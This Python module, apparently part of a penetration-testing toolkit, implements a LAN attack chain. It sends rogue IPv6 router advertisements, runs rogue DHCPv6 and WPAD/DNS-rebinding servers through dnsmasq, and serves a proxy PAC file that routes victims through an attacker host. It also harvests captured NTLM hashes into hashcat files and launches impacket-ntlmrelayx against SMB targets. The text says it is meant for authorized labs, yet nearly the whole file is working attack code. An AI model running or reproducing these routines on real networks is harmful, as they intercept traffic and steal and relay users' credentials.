"""IPv6 RA/DHCPv6, WPAD/rebinding lab, NTLM export and SMB relay chain.

Authorized lab tooling built on the existing LAN Ops / Responder / MITM
stack.  Active network actions are started by the screen behind scope and
explicit confirmation, log under ``loot/netpoison`` and clean up temporary
addresses/servers on stop.
"""

from __future__ import annotations

import ipaddress
import os
import re
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from threading import Thread

from ..jobs import stream_command
from . import lanops
from .capability import run, tool

TOOLS = ("dnsmasq", "responder", "nxc", "hashcat", "tshark", "tcpdump",
         "impacket-ntlmrelayx")
HASH_RE = re.compile(
    r"NTLMv?(?P<ver>[12])[- ]?(?:SSP )?Hash\s*:\s*(?P<hash>\S.*)$",
    re.IGNORECASE)
IPV4_RE = re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}\b")


def _scapy() -> bool:
    try:
        import scapy.all  # noqa: F401
        return True
    except Exception:
        return False


def available() -> dict[str, bool]:
    tools = {name: tool(name) is not None for name in TOOLS}
    tools["scapy"] = _scapy()
    tools["dnsmasq"] = tool("dnsmasq") is not None
    tools["ntlmrelayx"] = relay_tool() is not None
    return tools


def loot_dir(paths) -> Path:
    root = Path(paths.data) / "loot" / "netpoison"
    root.mkdir(parents=True, exist_ok=True, mode=0o700)
    return root


def link_local_from_mac(mac: str) -> str:
    try:
        parts = [int(part, 16) for part in str(mac).split(":") if part]
    except ValueError:
        return "fe80::1"
    if len(parts) != 6 or any(part < 0 or part > 255 for part in parts):
        return "fe80::1"
    parts[0] ^= 0x02
    eui = parts[:3] + [0xFF, 0xFE] + parts[3:]
    groups = [f"{eui[index] << 8 | eui[index + 1]:x}"
              for index in range(0, 8, 2)]
    return "fe80::" + ":".join(groups)


def iface_mac(iface: str) -> str:
    try:
        return Path(f"/sys/class/net/{iface}/address").read_text().strip()
    except OSError:
        return ""


def dhcpv6_plan(iface: str, prefix: str = "fd00:c1::/64",
                dns: str = "", lease: str = "1h",
                log_path: str = "") -> dict:
    try:
        network = ipaddress.IPv6Network(prefix, strict=False)
    except ValueError as exc:
        raise ValueError(f"invalid IPv6 prefix: {prefix}") from exc
    address = str(network.network_address + 1)
    dns_addr = str(dns or address).strip()
    try:
        ipaddress.IPv6Address(dns_addr)
    except ValueError as exc:
        raise ValueError(f"invalid DNS IPv6 address: {dns_addr}") from exc
    lines = [
        f"interface={iface}",
        "bind-interfaces",
        "no-resolv",
        "no-hosts",
        f"dhcp-range=::100,::1ff,constructor:{iface},64,{lease}",
        f"dhcp-option=option6:dns-server,[{dns_addr}]",
        "enable-ra",
        "dhcp-authoritative",
        "log-dhcp",
        "log-queries",
    ]
    if log_path:
        lines.append(f"log-facility={log_path}")
    return {
        "iface": iface,
        "prefix": str(network),
        "address": address,
        "dns": dns_addr,
        "conf": "\n".join(lines) + "\n",
    }


def wpad_plan(iface: str, ip: str, domain: str = "rebind.test",
              log_path: str = "") -> dict:
    try:
        ip = str(ipaddress.IPv4Address(ip))
    except ValueError as exc:
        raise ValueError(f"invalid IPv4 address: {ip}") from exc
    domain = (domain or "rebind.test").strip().strip(".") or "rebind.test"
    lines = [
        f"interface={iface}",
        "bind-interfaces",
        "no-resolv",
        "no-hosts",
        f"address=/wpad/{ip}",
        f"address=/{domain}/{ip}",
        "local-ttl=1",
        "log-queries",
    ]
    if log_path:
        lines.append(f"log-facility={log_path}")
    return {"iface": iface, "ip": ip, "domain": domain,
            "conf": "\n".join(lines) + "\n"}


def pac_text(proxy_host: str, proxy_port: int = 8080) -> str:
    return (
        "function FindProxyForURL(url, host) {\n"
        f'  return "PROXY {proxy_host}:{int(proxy_port)}; DIRECT";\n'
        "}\n"
    )


class PacServer:
    """Tiny HTTP server for wpad.dat/proxy.pac lab testing."""

    def __init__(self, body: str, port: int = 80, log=None):
        self.body = body
        self.port = int(port)
        self.log = log
        self.server: ThreadingHTTPServer | None = None
        self.thread: Thread | None = None
        self.error = ""

    def start(self) -> bool:
        body = self.body
        log = self.log

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, *_args):
                return

            def do_GET(self):  # noqa: N802
                path = self.path.split("?", 1)[0].lower()
                if path in ("/wpad.dat", "/proxy.pac", "/wpad", "/"):
                    data = body.encode("utf-8")
                    self.send_response(200)
                    self.send_header("Content-Type",
                                     "application/x-ns-proxy-autoconfig")
                    self.send_header("Content-Length", str(len(data)))
                    self.end_headers()
                    self.wfile.write(data)
                    if log:
                        log(f"+ PAC served {path}")
                else:
                    self.send_response(404)
                    self.end_headers()

        try:
            self.server = ThreadingHTTPServer(("0.0.0.0", self.port), Handler)
            self.server.daemon_threads = True
            self.thread = Thread(target=self.server.serve_forever,
                                 name="cinder-pac", daemon=True)
            self.thread.start()
            return True
        except OSError as exc:
            self.error = str(exc)
            return False

    def stop(self) -> None:
        server, self.server = self.server, None
        if server is not None:
            try:
                server.shutdown()
                server.server_close()
            except Exception:
                pass


def send_ra(job, iface: str, prefix: str = "fd00:c1::/64",
            dns: str = "", duration: int = 60, interval: float = 1.0,
            m_flag: bool = True, o_flag: bool = True) -> int:
    try:
        from scapy.all import (Ether, ICMPv6ND_RA, ICMPv6NDOptPrefixInfo,
                               ICMPv6NDOptRDNSS, ICMPv6NDOptSrcLLAddr, IPv6,
                               sendp)
    except Exception as exc:
        job.log(f"!scapy unavailable: {exc}")
        return 1
    mac = iface_mac(iface)
    if not mac:
        job.log(f"!cannot read MAC for {iface}")
        return 1
    try:
        network = ipaddress.IPv6Network(prefix, strict=False)
    except ValueError as exc:
        job.log(f"!{exc}")
        return 1
    src = link_local_from_mac(mac)
    dns_addr = str(dns or src)
    try:
        ipaddress.IPv6Address(dns_addr)
    except ValueError:
        job.log(f"!invalid IPv6 DNS address: {dns_addr}")
        return 1
    packet = (
        Ether(src=mac, dst="33:33:00:00:00:01")
        / IPv6(src=src, dst="ff02::1")
        / ICMPv6ND_RA(chlim=64, M=1 if m_flag else 0,
                      O=1 if o_flag else 0, routerlifetime=1800)
        / ICMPv6NDOptPrefixInfo(prefix=str(network.network_address),
                                plen=network.prefixlen, L=1, A=1,
                                validlifetime=3600, preferredlifetime=1800)
        / ICMPv6NDOptRDNSS(dns=[dns_addr], lifetime=1800)
        / ICMPv6NDOptSrcLLAddr(lladdr=mac)
    )
    duration = max(1, min(600, int(duration)))
    interval = max(0.2, min(10.0, float(interval)))
    job.log(f"# rogue IPv6 RA on {iface} prefix {network} dns {dns_addr} "
            f"for {duration}s")
    sent = 0
    deadline = time.monotonic() + duration
    while time.monotonic() < deadline and not job.cancel_event.is_set():
        try:
            sendp(packet, iface=iface, verbose=False)
            sent += 1
        except Exception as exc:
            job.log(f"!send failed: {exc}")
            return 1
        if sent == 1:
            job.log(f"+ RA sent, M={int(m_flag)} O={int(o_flag)}")
        job.progress(min(0.99, (duration - max(0, deadline - time.monotonic())) / duration),
                     f"RA {sent}")
        job.cancel_event.wait(interval)
    job.log(f"+ sent {sent} router advertisements")
    return 0


def run_dhcpv6(job, paths, iface: str, prefix: str = "fd00:c1::/64",
               dns: str = "", duration: int = 120) -> int:
    if tool("dnsmasq") is None:
        job.log("!dnsmasq is not installed")
        return 127
    try:
        plan = dhcpv6_plan(iface, prefix=prefix, dns=dns,
                           log_path=str(loot_dir(paths) / "dhcpv6.log"))
    except ValueError as exc:
        job.log(f"!{exc}")
        return 1
    conf = loot_dir(paths) / "dhcpv6.conf"
    conf.write_text(plan["conf"], encoding="utf-8")
    addr = f"{plan['address']}/{plan['prefix'].split('/')[-1]}"
    rc, out, err = run(["ip", "-6", "addr", "add", addr, "dev", iface], timeout=5)
    added = rc == 0
    if not added and err.strip() and "File exists" not in err and "RTNETLINK" not in err:
        job.log(f"!{err.strip()[:100]}")
    job.log(f"# DHCPv6 DNS on {iface}: range {plan['prefix']} ::100-::1ff, "
            f"DNS {plan['dns']}")
    job.log(f"+ config {conf}")
    try:
        code = stream_command(
            job, ["dnsmasq", "--no-daemon", "--conf-file=" + str(conf)],
            timeout=max(5, min(600, int(duration))))
    finally:
        if added:
            run(["ip", "-6", "addr", "del", addr, "dev", iface], timeout=5)
    return code


def run_wpad(job, paths, iface: str, ip: str,
             domain: str = "rebind.test", duration: int = 120,
             proxy_port: int = 8080, pac_port: int = 80) -> int:
    if tool("dnsmasq") is None:
        job.log("!dnsmasq is not installed")
        return 127
    try:
        plan = wpad_plan(iface, ip, domain=domain,
                         log_path=str(loot_dir(paths) / "wpad-dns.log"))
    except ValueError as exc:
        job.log(f"!{exc}")
        return 1
    conf = loot_dir(paths) / "wpad.conf"
    conf.write_text(plan["conf"], encoding="utf-8")
    body = pac_text(plan["ip"], proxy_port)
    pac = PacServer(body, port=pac_port, log=job.log)
    pac_ok = pac.start()
    if pac_ok:
        job.log(f"+ PAC server http://{plan['ip']}:{pac_port}/wpad.dat")
    else:
        job.log(f"!PAC server could not bind :{pac_port}: {pac.error}")
    job.log(f"# DNS lab on {iface}: wpad and {plan['domain']} -> {plan['ip']}")
    job.log(f"+ config {conf}")
    try:
        code = stream_command(
            job, ["dnsmasq", "--no-daemon", "--conf-file=" + str(conf)],
            timeout=max(5, min(600, int(duration))))
    finally:
        pac.stop()
    return code


def parse_ntlm_hashes(text: str) -> list[dict]:
    found: list[dict] = []
    seen: set[str] = set()
    for line in str(text or "").splitlines():
        match = HASH_RE.search(line)
        if not match:
            continue
        version = match.group("ver")
        value = match.group("hash").strip().strip('"\'')
        if len(value) < 20 or value in seen:
            continue
        seen.add(value)
        parts = value.split(":")
        username = parts[0] if parts else ""
        domain = parts[2] if len(parts) > 2 else ""
        found.append({"version": version, "hash": value,
                      "username": username, "domain": domain})
    return found


def hash_sources(paths) -> list[Path]:
    roots = [Path(paths.data) / "loot", Path(paths.data) / "payload-data"]
    found: list[Path] = []
    for root in roots:
        if not root.is_dir():
            continue
        for base, dirs, files in os.walk(root):
            # Skip huge PCAP/archive trees.
            dirs[:] = [name for name in dirs if name not in ("cache",)]
            for name in files:
                path = Path(base) / name
                if path.suffix.lower() not in (".txt", ".log", ".json", ""):
                    continue
                try:
                    if path.stat().st_size > 8 * 1024 * 1024:
                        continue
                except OSError:
                    continue
                found.append(path)
    return found


def export_hashes(paths) -> dict:
    entries: list[dict] = []
    seen: set[str] = set()
    for path in hash_sources(paths):
        try:
            text = path.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        if "NTLM" not in text:
            continue
        for item in parse_ntlm_hashes(text):
            if item["hash"] in seen:
                continue
            seen.add(item["hash"])
            item["source"] = str(path)
            entries.append(item)
    root = loot_dir(paths)
    v2 = [item["hash"] for item in entries if item["version"] == "2"]
    v1 = [item["hash"] for item in entries if item["version"] == "1"]
    outputs = {}
    if v2:
        target = root / "ntlm-v2-5600.txt"
        target.write_text("\n".join(v2) + "\n", encoding="utf-8")
        try:
            os.chmod(target, 0o600)
        except OSError:
            pass
        outputs["5600"] = target
    if v1:
        target = root / "ntlm-v1-5500.txt"
        target.write_text("\n".join(v1) + "\n", encoding="utf-8")
        try:
            os.chmod(target, 0o600)
        except OSError:
            pass
        outputs["5500"] = target
    return {"count": len(entries), "v2": len(v2), "v1": len(v1),
            "entries": entries, "outputs": outputs}


def relay_tool() -> str:
    for name in ("impacket-ntlmrelayx", "ntlmrelayx.py"):
        found = tool(name)
        if found:
            return found
    for path in ("/usr/share/doc/python3-impacket/examples/ntlmrelayx.py",
                 "/usr/lib/python3/dist-packages/impacket/examples/ntlmrelayx.py",
                 "/opt/impacket/examples/ntlmrelayx.py"):
        if Path(path).is_file():
            return path
    return ""


def relay_argv(tool_path: str, targets_file: Path, socks: bool = True) -> list[str]:
    argv = [tool_path, "-tf", str(targets_file), "-smb2support"]
    if socks:
        argv.append("-socks")
    return argv


def relay_hosts(lines: list[str]) -> list[str]:
    """Extract unique host entries from an nxc relay candidate list."""
    hosts: list[str] = []
    skip = {"smb", "ldap", "http", "https", "wpad", "rpc", "nxc", "target"}
    host_re = re.compile(r"^[A-Za-z0-9](?:[A-Za-z0-9.-]{0,251}[A-Za-z0-9])?$")
    for raw in lines:
        line = str(raw).strip()
        if not line or line.startswith(("#", "$", "+", "!", "-", "[")):
            continue
        found: list[str] = []
        for match in IPV4_RE.findall(line):
            try:
                ipaddress.IPv4Address(match)
            except ValueError:
                continue
            if match not in found:
                found.append(match)
        if not found:
            token = line.split()[0]
            if (token.lower() in skip or not host_re.match(token)
                    or token.lower().startswith(("http", "smb", "ldap"))):
                continue
            found.append(token)
        for host in found:
            if host not in hosts:
                hosts.append(host)
    return hosts


def latest_relay_candidates(paths) -> tuple[Path | None, list[str]]:
    root = Path(paths.data) / "loot" / "lanops"
    candidates: list[Path] = []
    if root.is_dir():
        candidates.extend(root.glob("relay-candidates-*.txt"))
    candidates = sorted(candidates, key=lambda p: p.stat().st_mtime, reverse=True)
    for path in candidates:
        try:
            lines = path.read_text(encoding="utf-8", errors="replace").splitlines()
        except OSError:
            continue
        hosts = relay_hosts(lines)
        if hosts:
            return path, hosts
    return None, []


def run_relay(job, paths, targets_file, socks: bool = True,
              timeout: int = 300) -> int:
    tool_path = relay_tool()
    if not tool_path:
        job.log("!impacket-ntlmrelayx is not installed")
        return 127
    try:
        lines = Path(targets_file).read_text(
            encoding="utf-8", errors="replace").splitlines()
    except OSError as exc:
        job.log(f"!cannot read relay targets: {exc}")
        return 1
    hosts = relay_hosts(lines)
    if not hosts:
        job.log("!relay target list is empty")
        return 1
    clean = loot_dir(paths) / "relay-targets.txt"
    try:
        clean.write_text("\n".join(hosts) + "\n", encoding="utf-8")
        os.chmod(clean, 0o600)
    except OSError as exc:
        job.log(f"!cannot write relay targets: {exc}")
        return 1
    argv = relay_argv(tool_path, clean, socks=socks)
    job.log(f"# relaying to {len(hosts)} targets from {clean}")
    code = stream_command(job, argv, timeout=max(5, min(600, int(timeout))))
    log_path = loot_dir(paths) / (
        "relay-run-%s.log" % time.strftime("%Y%m%d-%H%M%S", time.localtime()))
    try:
        log_path.write_text("\n".join(str(line) for line in job.lines) + "\n",
                            encoding="utf-8")
        os.chmod(log_path, 0o600)
        job.log(f"+ saved {log_path}")
    except OSError:
        pass
    return code


def chain_lines(paths) -> list[str]:
    st = lanops.status()
    tools = available()
    relay_path, hosts = latest_relay_candidates(paths)
    export = export_hashes(paths)
    lines = [
        "# SMB relay chain",
        f"interface   {st['detail']}",
        f"carrier     {'up' if st['carrier'] else 'down'}",
        f"scapy       {'yes' if tools.get('scapy') else 'no'}",
        f"dnsmasq     {'yes' if tools.get('dnsmasq') else 'no'}",
        f"responder   {'yes' if tools.get('responder') else 'no'}",
        f"nxc         {'yes' if tools.get('nxc') else 'no'}",
        f"relay tool  {relay_tool() or 'missing'}",
        f"targets     {(str(relay_path) + ' · ' + str(len(hosts)) + ' lines') if relay_path else 'none'}",
        f"NTLM hashes {export['count']} ({export['v2']} v2 / {export['v1']} v1)",
        "",
        "# steps",
        "1. Relay candidates -> nxc SMB signing check",
        "2. Responder poison -> capture NTLMv2",
        "3. Export hashes -> hashcat -m 5600",
        "4. Relay targets -> impacket-ntlmrelayx",
        "",
        "Use only on authorized lab networks.",
    ]
    if export["outputs"]:
        lines += ["", "# hashcat files"]
        for mode, path in export["outputs"].items():
            lines.append(f"-m {mode}  {path}")
    if hosts:
        lines += ["", "# relay candidates"]
        lines += hosts[:12]
    return lines


def short_status() -> str:
    st = lanops.status()
    if not st["name"]:
        return "no ethernet"
    if not st["carrier"]:
        return "no carrier"
    return "IPv6 RA + relay"


def status_lines(paths) -> list[str]:
    st = lanops.status()
    tools = available()
    return [
        "# NetPoison",
        f"interface  {st['detail']}",
        f"ipv4       {st['cidr'] or '-'}",
        f"gateway    {st['gateway'] or '-'}",
        "",
        "# tools",
        *[f"{name:<12} {'yes' if ok else 'no'}" for name, ok in tools.items()],
        "",
        "# scope",
        "Layer-2 lab actions only. Confirmations",
        "are required before any active send.",
        "Use only on networks you own or have",
        "written authorization to test.",
    ]
